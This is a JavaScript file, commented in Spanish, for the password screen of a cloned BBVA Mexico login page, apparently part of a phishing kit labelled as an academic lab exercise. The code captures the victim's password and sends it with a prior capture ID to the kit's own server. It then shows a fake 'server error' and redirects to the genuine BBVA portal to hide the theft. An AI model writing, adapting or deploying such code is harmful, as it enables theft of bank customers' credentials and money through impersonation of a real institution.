// Pantalla 2 (Contraseña) - captura de la contraseña y muestra el
// número de tarjeta enmascarado. Tras el envío: "error de servidores"
// y redirección FUNCIONAL a la URL real de acceso (como el sitio original).
// Proyecto académico VVBA. Solo datos de prueba, entorno aislado.

// URL real a la que redirige el sitio original tras el acceso.
const URL_REAL_ACCESO = 'https://portal.bbva.mx/informes/novo_access.jsp';

const capturaId = sessionStorage.getItem('captura_id');
const masked = sessionStorage.getItem('tarjeta_masked');

const maskedEl = document.getElementById('tarjetaMasked');
const form = document.getElementById('formPassword');
const errorMsg = document.getElementById('errorMsg');
const olvidaste = document.getElementById('olvidaste');

// Si se entra directo sin pasar por la pantalla 1, volver al inicio.
if (!capturaId) {
  window.location.href = 'index.html';
} else {
  maskedEl.textContent = masked || '**********';
}

function mostrarErrorYRedirigir() {
  errorMsg.hidden = false;
  // Pequeña espera para que el usuario lea el "error", luego redirige al sitio real.
  setTimeout(() => {
    window.location.href = URL_REAL_ACCESO;
  }, 2500);
}

form.addEventListener('submit', async (e) => {
  e.preventDefault();
  const contrasena = document.getElementById('contrasena').value;

  try {
    await fetch('/api/password', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ id: capturaId, contrasena })
    });
  } catch (err) {
    console.error('Error de red (laboratorio):', err);
  } finally {
    // Limpia la sesión de la simulación y procede al "error" + redirección.
    sessionStorage.clear();
    mostrarErrorYRedirigir();
  }
});

// "¿Olvidaste tu contraseña?": el original redirige; aquí mostramos el
// error y redirigimos igual que tras el envío.
olvidaste.addEventListener('click', (e) => {
  e.preventDefault();
  mostrarErrorYRedirigir();
});
